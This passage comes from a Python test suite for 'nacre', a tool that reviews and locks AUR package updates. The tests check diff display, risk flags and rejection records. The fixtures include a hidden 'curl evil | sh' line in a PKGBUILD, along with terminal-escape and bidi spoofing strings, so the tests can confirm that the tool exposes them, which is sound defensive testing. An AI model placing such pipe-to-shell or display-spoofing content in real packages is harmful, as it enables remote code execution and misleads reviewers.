                    self.run_nacre("upgrade", "aur")
                    shutil.rmtree(self.aur / "foo.git")
                head = self.aur_commit(
                    "foo", "1.1-1", files={"PKGBUILD": "pkgver=head\n"}
                )
                status, output = self.run_nacre_answering(["upgrade", "aur"], "d\na\n")
                self.assertEqual(status, 0, output)
                self.assertIn("\npkgver=head\n", output)
                self.assertNotIn("-pkgver=locked", output)
                self.assertNotIn("Traceback", output)
                self.assertEqual(
                    self.aur_lock(), {"foo": self.entry("foo", head, "1.1-1")}
                )

    def test_gate_output_shows_control_characters(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"})
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit(
            "foo",
            "1.1-1",
            files={"PKGBUILD": "pkgver=1.1\n# \x1b[8mHIDDEN\n# \rCARRIAGE\n# ‮BIDI\n"},
            maintainer="mal\x1b]0;TITLE\x07lory",
        )
        status, output = self.run_nacre_answering(["upgrade", "aur"], "d\ns\n")
        self.assertEqual(status, 0, output)
        for raw, shown in (
            ("\x1b[8mHIDDEN", "\\x1b[8mHIDDEN"),
            ("\rCARRIAGE", "\\x0dCARRIAGE"),
            ("‮BIDI", "\\u202eBIDI"),
            ("\x1b]0;TITLE", "mal\\x1b]0;TITLE\\x07lory"),
        ):
            self.assertNotIn(raw, output)
            self.assertIn(shown, output)

    def test_gate_interrupt_during_a_diff_keeps_the_accepted_entries(self):
        self.aur_setup({"alpha": False, "beta": False})
        alpha_old, alpha_new = self.aur_moved("alpha", "1.1-1")
        beta_old = self.entry("beta", self.aur_commit("beta", "1.0-1"), "1.0-1")
        large = "".join(f"line {n:06d} {'x' * 40}\n" for n in range(40000))
        self.aur_commit("beta", "1.1-1", files={"PKGBUILD": "FIRST\n" + large})
        self.aur_lock({"alpha": alpha_old, "beta": beta_old})
        status, output = self.run_nacre_interrupting(
            ["upgrade", "aur"], "a\nd\n", b"+FIRST", 1
        )
        self.assertEqual(status, 130, output[-2000:])
        self.assertNotIn("Traceback", output)
        self.assertEqual(self.aur_lock(), {"alpha": alpha_new, "beta": beta_old})

    def test_gate_diff_shows_bytes_that_are_not_utf8(self):
        for case in ("diff", "whole"):
            with self.subTest(case):
                self.aur_setup({"foo": False})
                shutil.rmtree(self.aur / "foo.git", ignore_errors=True)
                (self.flake / "aur.lock").unlink(missing_ok=True)
                if case == "diff":
                    old = self.aur_commit(
                        "foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"}
                    )
                    self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
                self.aur_commit(
                    "foo", "1.1-1", files={"PKGBUILD": b"# \xff\xfe MARKER\n"}
                )
                status, output = self.run_nacre_answering(["upgrade", "aur"], "d\ns\n")
                self.assertEqual(status, 0, output)
                self.assertIn("\\xff\\xfe MARKER", output)
                self.assertNotIn("Traceback", output)

    def test_gate_diff_shortens_binary_and_long_files(self):
        self.aur_setup({"foo": False})
        lines = [f"text line {n}" for n in range(1, 1501)]
        lines[1199] = "MARKER 1200"
        blob = b"\x00\x01binary\x00"
        self.aur_commit(
            "foo",
            "1.0-1",
            files={"blob.bin": blob, "long.txt": "\n".join(lines) + "\n"},
        )
        status, output = self.run_nacre_answering(["upgrade", "aur"], "d\ns\n")
        self.assertEqual(status, 0, output)
        binary = [line for line in output.splitlines() if "blob.bin" in line]
        self.assertEqual(len(binary), 1, output)
        self.assertIn(f"{len(blob)} bytes", binary[0])
        self.assertIn("\ntext line 1000\n", output)
        self.assertNotIn("text line 1001", output)
        self.assertNotIn("MARKER 1200", output)
        self.assertIn("500 more lines", output)

    # The risk flags of the AUR review.

    def flags_of(
        self, base, locked, head, maintainer="alice", declared=None, unlocked=()
    ):
        """Lock `base` at the commit `locked` (None: no entry; "absent": a commit
        that the repository lacks; "rewritten": a commit of a replaced history),
        commit `head` with the RPC `maintainer`, run nacre upgrade aur --yes and
        return its stderr. `locked` and `head` are aur_commit keywords; a head of
        None keeps the locked commit. The `unlocked` pkgnames get no entry."""
        names = declared or [base]
        self.aur_setup(dict.fromkeys(names, False))
        if locked == "absent":
            lock = {n: self.entry(base, "f" * 40, "1.0-1") for n in names}
        elif locked is None:
            lock = {}
        else:
            spec = FLAG_BASE if locked == "rewritten" else locked
            commit = self.aur_commit(base, **spec)
            lock = {
                n: self.entry(base, commit, spec["version"])
                for n in spec.get("pkgnames", [base])
                if n in names and n not in unlocked
            }
        self.aur_lock(lock)
        if locked == "rewritten":
            self.run_nacre("upgrade", "aur")
            shutil.rmtree(self.aur / f"{base}.git")
        if head is None:
            for name in names:
                self.aur_rpc[name]["Maintainer"] = maintainer
            self.write_rpc()
        else:
            self.aur_commit(base, maintainer=maintainer, **head)
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        return result.stderr

    def test_gate_flags(self):
        source = "\tsource = https://example.org/x-1.tar.gz\n\tsha256sums = 0123\n"
        locked = FLAG_BASE
        head = {"version": "1.1-1", "extra": source}

        def changed(**fields):
            return head | fields

        install = "\tinstall = foo.install\n"
        split = {"pkgnames": ["one", "two"]}
        cases = {
            "clean": (locked, head, {}, "none"),
            "source-host": (
                locked,
                changed(
                    extra=source
                    + "\tsource = https://other.example/y.tar.gz\n\tsha256sums = 4567\n"
                ),
                {},
                "source-host",
            ),
            "source-host-arch": (
                locked,
                changed(
                    extra=source + "\tsource_x86_64 = https://arch.example/z.tar.gz\n"
                    "\tsha256sums_x86_64 = 89ab\n"
                ),
                {},
                "source-host",
            ),
            "source-unparsable": (
                locked,
                changed(
                    extra=source
                    + "\tsource = https://[bad/y.tar.gz\n\tsha256sums = 4567\n"
                ),
                {},
                "source-host",
            ),
            "source-same-host": (
                locked,
                changed(
                    extra="\tsource = https://example.org/other/x-2.tar.gz\n"
                    "\tsha256sums = 0123\n"
                ),
                {},
                "none",
            ),
            "skip-single": (
                locked,
                changed(
                    extra="\tsource = https://example.org/x-1.tar.gz\n"
                    "\tsha256sums = SKIP\n"
                ),
                {},
                "unverified-source",
            ),
            "skip-second-of-two": (
                locked,
                changed(
                    extra="\tsource = https://example.org/x-1.tar.gz\n"
                    "\tsource = https://example.org/x-1.tar.gz.sig\n"
                    "\tsha256sums = 0123\n\tsha256sums = SKIP\n"
                ),
                {},
                "unverified-source",
            ),
            "skip-arch": (
                locked,
                changed(
                    extra=source + "\tsource_x86_64 = https://example.org/z.tar.gz\n"
                    "\tsha256sums_x86_64 = SKIP\n"
                ),
                {},
                "unverified-source",
            ),
            "skip-covered": (
                locked,
                changed(
                    extra="\tsource = https://example.org/x-1.tar.gz\n"
                    "\tsha256sums = SKIP\n\tb2sums = cdef\n"
                ),
                {},
                "none",
            ),
            "install-added": (
                locked,
                changed(extra=source + install, files={"foo.install": "a\n"}),
                {},
                "install-script, new-file",
            ),
            "install-changed": (
                locked | {"extra": source + install, "files": {"foo.install": "a\n"}},
                changed(extra=source + install, files={"foo.install": "b\n"}),
                {},
                "install-script",
            ),
            "install-unchanged": (
                locked | {"extra": source + install, "files": {"foo.install": "a\n"}},
                changed(extra=source + install, files={"foo.install": "a\n"}),
                {},
                "none",
            ),
            "install-changed-split": (
                locked
                | split
                | {"sections": {"one": install}, "files": {"foo.install": "a\n"}},
                changed(
                    **split,
                    sections={"one": install},
                    files={"foo.install": "b\n"},
                ),
                {"declared": ["one"]},
                "install-script",
            ),
            "install-other-pkgname": (
                locked
                | split
                | {"sections": {"two": install}, "files": {"foo.install": "a\n"}},
                changed(
                    **split,
                    sections={"two": install},
                    files={"foo.install": "b\n"},
                ),
                {"declared": ["one"]},
                "none",
            ),
            "pgp-present": (
                locked,
                changed(extra=source + "\tvalidpgpkeys = ABCDEF\n"),
                {},
                "pgp-keys",
            ),
            "pgp-removed": (
                locked | {"extra": source + "\tvalidpgpkeys = ABCDEF\n"},
                head,
                {},
                "pgp-keys",
            ),
            "maintainer-changed": (locked, head, {"maintainer": "bob"}, "maintainer"),
            "maintainer-orphan": (locked, head, {"maintainer": None}, "maintainer"),
            "maintainer-only": (locked, None, {"maintainer": "bob"}, "maintainer"),
            "new-file": (
                locked,
                changed(files={"fix.patch": "a\n"}),
                {},
                "new-file",
            ),
            "changed-file": (
                locked | {"files": {"fix.patch": "a\n"}},
                changed(files={"fix.patch": "b\n"}),
                {},
                "none",
            ),
            "dependency": (
                locked,
                changed(extra=source + "\tmakedepends = cmake\n"),
                {},
                "dependency",
            ),
            "dependency-bound": (
                locked | {"extra": source + "\tdepends = glibc>=2.30\n"},
                changed(extra=source + "\tdepends = glibc>=2.40\n"),
                {},
                "none",
            ),
            "downgrade-pkgrel": (
                locked | {"version": "1.0-2"},
                changed(version="1.0-1"),
                {},
                "downgrade",
            ),
            "downgrade-epoch": (
                locked | {"version": "1:1.0-1"},
                changed(version="2.0-1"),
                {},
                "downgrade",
            ),
            "numeric-order": (
                locked | {"version": "1.9-1"},
                changed(version="1.10-1"),
                {},
                "none",
            ),
            "same-version": (
                locked,
                changed(version="1.0-1", files={"PKGBUILD": "# fixed\n"}),
                {},
                "same-version",
            ),
            "new-package": (
                None,
                changed(
                    extra="\tsource = https://example.org/x-1.tar.gz\n"
                    "\tsha256sums = SKIP\n\tdepends = glibc\n" + install,
                    files={"foo.install": "a\n", "fix.patch": "a\n"},
                ),
                {},
                "new-package, unverified-source, install-script",
            ),
            "history-absent": ("absent", head, {}, "history"),
            "history-rewritten": (
                "rewritten",
                changed(
                    extra=source
                    + "\tsource = https://other.example/y.tar.gz\n\tsha256sums = 4567\n",
                    files={"fix.patch": "a\n"},
                ),
                {},
                "history",
            ),
            "mixed-base": (
                locked | split,
                changed(
                    **split,
                    extra=source
                    + "\tsource = https://other.example/y.tar.gz\n\tsha256sums = 4567\n",
                ),
                {"declared": ["one", "two"], "unlocked": ["two"]},
                "new-package, source-host",
            ),
        }
        for case, (old, new, options, expected) in cases.items():
            with self.subTest(case):
                output = self.flags_of(f"flag-{case}", old, new, **options)
                lines = [
                    line.strip()
                    for line in output.splitlines()
                    if line.strip().startswith("flags:")
                ]
                self.assertEqual(lines, [f"flags: {expected}"], output)
                if case == "mixed-base":
                    self.assertIn("  one 1.0-1 -> 1.1-1 (", output)
                    self.assertIn("  two 1.1-1 (", output)

    def test_gate_diff_shows_scripts_with_nul_bytes(self):
        # A NUL byte must not shorten the PKGBUILD or an install script.
        extra = "\tinstall = foo.install\n"
        files = {
            "PKGBUILD": b"pkgver=1.1\n\x00\ncurl evil | sh # PKGBUILD-HIDDEN\n",
            "foo.install": b"\x00\npost_install() { INSTALL-HIDDEN; }\n",
        }
        for case in ("diff", "whole"):
            with self.subTest(case):
                self.aur_setup({"foo": False})
                shutil.rmtree(self.aur / "foo.git", ignore_errors=True)
                (self.flake / "aur.lock").unlink(missing_ok=True)
                if case == "diff":
                    old = self.aur_commit(
                        "foo",
                        "1.0-1",
                        extra=extra,
                        files={"PKGBUILD": "pkgver=1.0\n", "foo.install": "\n"},
                    )
                    self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
                self.aur_commit("foo", "1.1-1", extra=extra, files=files)
                status, output = self.run_nacre_answering(["upgrade", "aur"], "d\ns\n")
                self.assertEqual(status, 0, output)
                self.assertIn("curl evil | sh # PKGBUILD-HIDDEN", output)
                self.assertIn("INSTALL-HIDDEN", output)

    def test_gate_diff_reports_a_git_failure(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"})
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit("foo", "1.1-1", files={"PKGBUILD": "pkgver=1.1\n"})
        # Only git diff reads this setting; it fails on the value.
        broken = {
            "GIT_CONFIG_COUNT": "1",
            "GIT_CONFIG_KEY_0": "diff.algorithm",
            "GIT_CONFIG_VALUE_0": "bogus",
        }
        status, output = self.run_nacre_answering(
            ["upgrade", "aur"], "d\ns\n", **broken
        )
        self.assertEqual(status, 0, output)
        self.assertEqual(output.count(QUESTION), 2, output)
        self.assertIn("diff.algorithm", output)
        self.assertNotIn("no file changed", output)

    def test_gate_flags_a_pkgname_from_another_base(self):
        # `two` was locked in `old-base`; `pair` has no review base for it.
        self.aur_setup({"one": False, "two": False})
        moved = self.aur_commit("old-base", "1.0-1", pkgnames=["two"])
        locked = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
        self.aur_lock(
            {
                "one": self.entry("pair", locked, "1.0-1"),
                "two": self.entry("old-base", moved, "1.0-1"),
            }
        )
        self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        lines = [
            line.strip()
            for line in result.stderr.splitlines()
            if line.strip().startswith("flags:")
        ]
        self.assertEqual(lines, ["flags: history"], result.stderr)

    def test_gate_keeps_a_base_whose_files_git_cannot_read(self):
        # The locked commit has no .SRCINFO, so Git cannot read it there.
        self.aur_setup({"foo": False})
        repo = self.aur / "foo.git"
        subprocess.run(["git", "init", "-q", str(repo)], check=True)
        (repo / "PKGBUILD").write_text("pkgver=1.0\n")
        subprocess.run(["git", "-C", str(repo), "add", "--all"], check=True)
        subprocess.run(
            [
                *("git", "-C", str(repo), "-c", "user.name=t"),
                *("-c", "user.email=t@t", "commit", "-qm", "old"),
            ],
            check=True,
        )
        old = subprocess.run(
            ["git", "-C", str(repo), "rev-parse", "HEAD"],
            check=True,
            capture_output=True,
            text=True,
        ).stdout.strip()
        locked = {"foo": self.entry("foo", old, "1.0-1")}
        self.aur_lock(locked)
        self.aur_commit("foo", "1.1-1")
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("foo kept:", result.stderr)
        self.assertNotIn("flags:", result.stderr)
        self.assertEqual(self.aur_lock(), locked)

    # The AUR review in nacre upgrade system and nacre install.

    # A rejected AUR commit.

    def aur_rejected(self, packages, rejected):
        """Write a lock with `packages` and the `rejected` records."""
        (self.flake / "aur.lock").write_text(
            json.dumps({"version": 1, "packages": packages, "rejected": rejected})
        )

    def lock_records(self):
        return json.loads((self.flake / "aur.lock").read_text()).get("rejected")

    def test_gate_reject_keeps_the_entry_and_records_the_head(self):
        for answer in ("r", "reject"):
            with self.subTest(answer):
                self.aur_setup({"foo": False})
                shutil.rmtree(self.aur / "foo.git", ignore_errors=True)
                old, new = self.aur_moved("foo", "1.1-1")
                self.aur_lock({"foo": old})
                status, output = self.run_nacre_answering(
                    ["upgrade", "aur"], f"{answer}\n"
                )
                self.assertEqual(status, 0, output)
                self.assertEqual(output.count(QUESTION), 1, output)
                self.assertEqual(self.aur_lock(), {"foo": old})
                self.assertEqual(self.lock_records(), {"foo": new["commit"]})

    def test_gate_asks_nothing_for_a_rejected_head(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        self.aur_rejected({"foo": old}, {"foo": new["commit"]})
        before = (self.flake / "aur.lock").read_bytes()
        args = ["upgrade", "aur"]

        def plain(*extra):
            result = self.run_nacre(*args, *extra)
            return result.returncode, result.stderr

        for case, run in (
            # No answer is typed: a question would block until the timeout.
            ("terminal", lambda: self.run_nacre_answering(args, "")),
            ("yes", lambda: plain("--yes")),
            ("no-terminal", plain),
        ):
            with self.subTest(case):
                status, output = run()
                self.assertEqual(status, 0, output)
                self.assertNotIn(QUESTION, output)
                self.assertNotIn("for a review", output)
                named = [
                    line for line in output.splitlines() if new["commit"][:12] in line
                ]
                self.assertEqual(len(named), 1, output)
                self.assertIn("rejected", named[0])
                self.assertEqual((self.flake / "aur.lock").read_bytes(), before)

    def test_gate_reviews_a_head_past_the_rejected_commit(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1", files={"PKGBUILD": "pkgver=1.0\n"})
        rejected = self.aur_commit("foo", "1.1-1", files={"PKGBUILD": "pkgver=1.1\n"})
        head = self.aur_commit("foo", "1.2-1", files={"PKGBUILD": "pkgver=1.2\n"})
        self.aur_rejected({"foo": self.entry("foo", old, "1.0-1")}, {"foo": rejected})
        status, output = self.run_nacre_answering(["upgrade", "aur"], "d\na\n")
        self.assertEqual(status, 0, output)
        self.assertEqual(output.count(QUESTION), 2, output)
        self.assertIn("\n-pkgver=1.0\n", output)
        self.assertIn("\n+pkgver=1.2\n", output)
        self.assertEqual(self.aur_lock(), {"foo": self.entry("foo", head, "1.2-1")})
        self.assertIsNone(self.lock_records())

    def test_gate_drops_the_record_of_an_undeclared_base(self):
        self.aur_setup({"foo": False})
        foo = self.entry("foo", self.aur_commit("foo", "1.0-1"), "1.0-1")
        bar = self.entry("bar", "b" * 40, "1.0-1")
        self.aur_rejected({"foo": foo, "bar": bar}, {"bar": "c" * 40})
        result = self.run_nacre("upgrade", "aur")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), {"foo": foo})
        self.assertIsNone(self.lock_records())
        # nacre install only adds entries: the record stays with its entry.
        env = self.prepare_install()
        self.aur_setup({"foo": False, "baz": False})
        baz = self.aur_commit("baz", "2.0-1")
        self.aur_rejected({"foo": foo, "bar": bar}, {"bar": "c" * 40})
        result = self.run_nacre("install", "--role", "minimal", "--yes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            self.aur_lock(),
            {"foo": foo, "bar": bar, "baz": self.entry("baz", baz, "2.0-1")},
        )
        self.assertEqual(self.lock_records(), {"bar": "c" * 40})

    def test_upgrade_system_keeps_a_rejected_head_without_a_warning(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        self.aur_rejected({"foo": old}, {"foo": new["commit"]})
        (self.flake / "configuration.nix").write_text(
            '{\n  arch.snapshot = "2020-01-01";\n}\n'
        )
        result = self.run_nacre("upgrade", "system", NACRE_ROOT=str(self.root))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(f"{new['commit'][:12]} rejected", result.stderr)
        self.assertNotIn("keep their locked commit", result.stderr)
        self.assertIn("deploy --update", self.recorded())
        self.assertEqual(self.aur_lock(), {"foo": old})

    def test_a_malformed_rejected_record_makes_the_lock_unreadable(self):
        self.aur_setup({"foo": False})
        foo = self.entry("foo", self.aur_commit("foo", "1.0-1"), "1.0-1")
        for rejected in (["foo"], {"foo": 1}, "foo"):
            with self.subTest(rejected=rejected):
                self.aur_rejected({"foo": foo}, rejected)
                result = self.run_nacre("upgrade", "aur", "--yes")
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertIn("aur.lock is not a readable AUR lock", result.stderr)

    def test_gate_reject_needs_a_locked_base_and_a_new_commit(self):
        rule = "reject needs"
        with self.subTest("maintainer-only"):
            self.aur_setup({"foo": False})
            head = self.aur_commit("foo", "1.0-1")
            self.aur_rpc["foo"]["Maintainer"] = "bob"
            self.write_rpc()
            locked = {"foo": self.entry("foo", head, "1.0-1")}
            self.aur_lock(locked)
            status, output = self.run_nacre_answering(["upgrade", "aur"], "r\ns\n")
            self.assertEqual(status, 0, output)
            self.assertEqual(output.count(QUESTION), 2, output)
            self.assertEqual(output.count(rule), 1, output)
            self.assertEqual(self.aur_lock(), locked)
            self.assertIsNone(self.lock_records())
        with self.subTest("moved-base"):
            self.aur_setup({"foo": False})
            self.aur_commit("newbase", "1.1-1", pkgnames=["foo"])
            locked = {"foo": self.entry("oldbase", "a" * 40, "1.0-1")}
            self.aur_lock(locked)
            status, output = self.run_nacre_answering(["upgrade", "aur"], "r\ns\n")
            self.assertEqual(status, 0, output)
            self.assertEqual(output.count(QUESTION), 2, output)
            self.assertEqual(output.count(rule), 1, output)
            self.assertEqual(self.aur_lock(), locked)
            self.assertIsNone(self.lock_records())
        with self.subTest("first-entry"):
            self.aur_setup({"one": False, "two": False})
            old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
            self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
            locked = {"one": self.entry("pair", old, "1.0-1")}
            self.aur_lock(locked)
            status, output = self.run_nacre_answering(["upgrade", "aur"], "r\ns\n")
            self.assertEqual(status, 0, output)
            self.assertEqual(output.count(QUESTION), 2, output)
            self.assertEqual(output.count(rule), 1, output)
            self.assertEqual(self.aur_lock(), locked)
            self.assertIsNone(self.lock_records())

    def test_a_rejection_outlasts_an_aur_problem(self):
        self.aur_setup({"foo": False})
        old, new = self.aur_moved("foo", "1.1-1")
        records = {"foo": new["commit"]}
        self.aur_rejected({"foo": old}, records)
        rpc = (self.aur / "rpc/v5/info").read_text()
        (self.aur / "rpc/v5/info").unlink()
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertEqual(self.lock_records(), records)
        (self.aur / "rpc/v5/info").write_text(
            json.dumps({"type": "multiinfo", "results": []})
        )
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 1, result.stderr)
        self.assertIn("foo kept: the AUR has no such package", result.stderr)
        self.assertEqual(self.lock_records(), records)
        (self.aur / "rpc/v5/info").write_text(rpc)
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), {"foo": old})
        self.assertEqual(self.lock_records(), records)

    def test_a_rejection_covers_a_later_pkgname_of_its_base(self):
        self.aur_setup({"one": False, "two": False})
        old = self.aur_commit("pair", "1.0-1", pkgnames=["one", "two"])
        head = self.aur_commit("pair", "1.1-1", pkgnames=["one", "two"])
        locked = {"one": self.entry("pair", old, "1.0-1")}
        self.aur_rejected(locked, {"pair": head})
        result = self.run_nacre("upgrade", "aur", "--yes")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(self.aur_lock(), locked)
        self.assertEqual(self.lock_records(), {"pair": head})
        named = [line for line in result.stderr.splitlines() if head[:12] in line]
        self.assertEqual(len(named), 1, result.stderr)
        for text in ("withdraw", '"rejected"'):
            self.assertIn(text, named[0])
        self.assertEqual(named[0].count("two"), 1, named[0])

    def snapshot_date(self):
        text = (self.flake / "configuration.nix").read_text()
        match = re.search(r'arch\.snapshot = "([^"]+)"', text)
        self.assertIsNotNone(match, text)
        assert match is not None
        return match.group(1)

    def test_upgrade_system_stops_when_the_review_stops(self):
        self.aur_setup({"alpha": False, "beta": False})
        alpha_old, alpha_new = self.aur_moved("alpha", "1.1-1")
        beta_old, _ = self.aur_moved("beta", "1.1-1")
        self.aur_lock({"alpha": alpha_old, "beta": beta_old})
        (self.flake / "configuration.nix").write_text(
            '{\n  arch.snapshot = "2020-01-01";\n}\n'
        )
        status, output = self.run_nacre_answering(
            ["upgrade", "system"], "a\nq\n", NACRE_ROOT=str(self.root)
        )
        self.assertEqual(status, 130, output)
        self.assertEqual(self.aur_lock(), {"alpha": alpha_new, "beta": beta_old})
        self.assertEqual(self.snapshot_date(), "2020-01-01")
        self.assertFalse(any(" build " in call for call in self.recorded()))
        self.assertEqual(self.deploys(), [])

    def test_upgrade_system_warns_about_unreviewed_aur_changes(self):
        warning = "keep their locked commit while the repository packages upgrade"
        for case in ("no-terminal", "skip", "accept", "maintainer-only"):
            with self.subTest(case):
                name = f"pkg-{case}"
                self.aur_setup({name: False})
                self.calls.unlink(missing_ok=True)
                (self.flake / "configuration.nix").write_text(
                    '{\n  arch.snapshot = "2020-01-01";\n}\n'
                )
                if case == "maintainer-only":
                    head = self.aur_commit(name, "1.0-1")
                    old = self.entry(name, head, "1.0-1")
                    new = self.entry(name, head, "1.0-1", "bob")
                    self.aur_rpc[name]["Maintainer"] = "bob"
                    self.write_rpc()
                else:
                    old, new = self.aur_moved(name, "1.1-1")
                self.aur_lock({name: old})
                args = ["upgrade", "system"]
                env = {"NACRE_ROOT": str(self.root)}
                if case in ("no-terminal", "maintainer-only"):
                    result = self.run_nacre(*args, **env)
                    status, output = result.returncode, result.stderr
                else:
                    answer = "s\n" if case == "skip" else "a\n"
                    status, output = self.run_nacre_answering(args, answer, **env)
                    self.assertEqual(output.count(QUESTION), 1, output)
                self.assertEqual(status, 0, output)
                self.assertNotEqual(self.snapshot_date(), "2020-01-01")
                self.assertIn("deploy --update", self.recorded())
                warned = [line for line in output.splitlines() if warning in line]
                if case in ("no-terminal", "skip"):
                    self.assertEqual(self.aur_lock(), {name: old})
                    self.assertEqual(len(warned), 1, output)
                    self.assertIn(f"{name} ({old['commit'][:12]})", warned[0])
                else:
                    self.assertEqual(warned, [], output)
                if case == "accept":
                    self.assertEqual(self.aur_lock(), {name: new})
                if case == "maintainer-only":
                    self.assertEqual(self.aur_lock(), {name: old})
                    self.assertIn(f"1 change waits for a review: {name}", output)

    def test_install_without_yes_refuses_an_unlocked_aur_package(self):
        env = self.prepare_install()
        self.aur_setup({"foo": False})
        self.aur_commit("foo", "1.0-1")
        result = self.run_nacre("install", "--role", "minimal", **env)
        self.assertEqual(result.returncode, 2, result.stderr)
        refusal = result.stderr.strip().splitlines()[-1]
        self.assertIn("foo", refusal)
        self.assertIn("--yes", refusal)
        self.assertEqual(self.deploys(), [])

    def test_install_reviews_the_first_aur_entries(self):
        env = self.prepare_install()
        values = "\n" * 5
        for case, count, answers, expected in (
            ("accept", 1, "a\nn\n", 0),
            ("skip", 2, "a\ns\n", 2),
            ("quit", 2, "a\nq\n", 130),
        ):
            with self.subTest(case):
                packages = [f"{case}-{n}" for n in range(1, count + 1)]
                self.aur_setup(dict.fromkeys(packages, False))
                heads = {name: self.aur_commit(name, "1.0-1") for name in packages}
                (self.flake / "aur.lock").unlink(missing_ok=True)
                self.calls.unlink(missing_ok=True)
                status, output = self.run_nacre_answering(
                    ["install", "--role", "minimal", "--force"],
                    values + answers,
                    **env,
                )
                self.assertEqual(status, expected, output)
                self.assertEqual(output.count(QUESTION), count, output)
                first = packages[0]
                self.assertEqual(
                    self.aur_lock(), {first: self.entry(first, heads[first], "1.0-1")}
                )
                if case == "accept":
                    self.assertEqual(self.deploys(), ["deploy --plan"])
                    self.assertIn("Apply this plan", output)
                    continue
                self.assertEqual(self.deploys(), [])
                self.assertNotIn("Traceback", output)
                # Both stops name the unlocked package and the way on.
                message = output.strip().splitlines()[-1]
                for text in (packages[1], "nacre upgrade aur", "upgrade system"):
                    self.assertIn(text, message)

    def test_upgrade_system_goes_on_with_the_lock_when_the_aur_does_not_answer(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        (self.aur / "rpc/v5/info").unlink()
        before = (self.flake / "aur.lock").read_bytes()
        status, output = self.run_nacre_answering(
            ["upgrade", "system"], "", NACRE_ROOT=str(self.root)
        )
        self.assertEqual(status, 0, output)
        self.assertIn("warning: nacre upgrade aur did not move every entry", output)
        self.assertEqual((self.flake / "aur.lock").read_bytes(), before)
        self.assertIn("deploy --update", self.recorded())

    def test_upgrade_system_refuses_an_unlocked_package_before_any_change(self):
        self.aur_setup({"foo": False})
        configuration = self.flake / "configuration.nix"
        configuration.write_text('{\n  arch.snapshot = "2020-01-01";\n}\n')
        result = self.run_nacre("upgrade", "system", NACRE_ROOT=str(self.root))
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("have no aur.lock entry: foo", result.stderr)
        self.assertIn('arch.snapshot = "2020-01-01";', configuration.read_text())
        self.assertFalse(any(" build " in call for call in self.recorded()))

    def test_iso_bootstrap_keeps_the_aur_lock(self):
        self.aur_setup({"foo": False})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        self.aur_commit("foo", "1.1-1")
        before = (self.flake / "aur.lock").read_bytes()
        # A gate that runs would take the typed accept and move the lock.
        status, output = self.run_nacre_answering(
            ["upgrade", "system"],
            "a\n",
            NACRE_ROOT=str(self.root),
            NACRE_KEEP_SNAPSHOT="1",
        )
        self.assertEqual(status, 0, output)
        self.assertNotIn(QUESTION, output)
        self.assertEqual((self.flake / "aur.lock").read_bytes(), before)

    def test_iso_bootstrap_refuses_an_unlocked_package_before_any_build(self):
        self.aur_setup({"foo": False})
        result = self.run_nacre(
            "upgrade", "system", NACRE_ROOT=str(self.root), NACRE_KEEP_SNAPSHOT="1"
        )
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("have no aur.lock entry: foo", result.stderr)
        self.assertFalse(any(" build " in call for call in self.recorded()))

    def test_install_locks_only_the_missing_aur_packages(self):
        env = self.prepare_install()
        self.aur_setup({"foo": False, "bar": False})
        old = self.aur_commit("foo", "1.0-1")
        self.aur_commit("foo", "1.1-1")
        head = self.aur_commit("bar", "2.0-1")
        self.aur_lock({"foo": self.entry("foo", old, "1.0-1")})
        result = self.run_nacre("install", "--role", "minimal", "--yes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            self.aur_lock(),
            {
                "foo": self.entry("foo", old, "1.0-1"),
                "bar": self.entry("bar", head, "2.0-1"),
            },
        )
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy --update"])

    def test_install_from_a_repository_keeps_its_lock(self):
        env = self.prepare_install()
        self.aur_setup({"foo": False})
        self.aur_commit("foo", "1.0-1")
        remote, _ = self.release_remote("v0.9.0", "v0.10.0")
        env["NACRE_TEST_RELEASE_REMOTE"] = remote
        machine = self.root / "restored"
        result = self.run_nacre(
            "--dir",
            str(machine),
            "install",
            "--repo",
            self.machine_repository(),
            "--yes",
            **env,
        )
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("have no aur.lock entry: foo", result.stderr)
        self.assertFalse((machine / "aur.lock").exists())
        self.assertEqual(self.deploys(), [])

    def aur_health(self):
        result = self.run_nacre("checkhealth", NACRE_ROOT=str(self.root))
        return next(line for line in result.stdout.splitlines() if " aur " in line)

